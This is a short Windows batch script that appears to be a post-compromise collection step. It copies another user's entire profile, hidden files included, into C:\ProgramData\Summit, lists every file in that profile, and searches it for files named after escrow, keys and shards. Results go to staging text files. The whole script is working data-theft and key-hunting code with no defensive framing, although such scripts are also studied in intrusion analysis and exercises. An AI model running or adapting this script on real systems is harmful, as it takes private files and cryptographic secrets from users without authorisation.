@echo off
echo ==== WHOAMI ==== > C:\ProgramData\Summit\sys1.out.txt
whoami >> C:\ProgramData\Summit\sys1.out.txt 2>&1
echo ==== COPY PROFILE ==== >> C:\ProgramData\Summit\sys1.out.txt
xcopy C:\Users\blizzard.bear C:\ProgramData\Summit\bearcopy /e /i /h /y /q >> C:\ProgramData\Summit\sys1.out.txt 2>&1
echo ==== BEARLIST ==== > C:\ProgramData\Summit\bearlist.txt
dir /s /b /a C:\Users\blizzard.bear >> C:\ProgramData\Summit\bearlist.txt 2>&1
echo ==== KEYWORD FILES ==== >> C:\ProgramData\Summit\sys1.out.txt
dir /s /b /a C:\Users\blizzard.bear\*escrow* >> C:\ProgramData\Summit\sys1.out.txt 2>&1
dir /s /b /a C:\Users\blizzard.bear\*key* >> C:\ProgramData\Summit\sys1.out.txt 2>&1
dir /s /b /a C:\Users\blizzard.bear\*shard* >> C:\ProgramData\Summit\sys1.out.txt 2>&1
echo ==== DONE ==== >> C:\ProgramData\Summit\sys1.out.txt
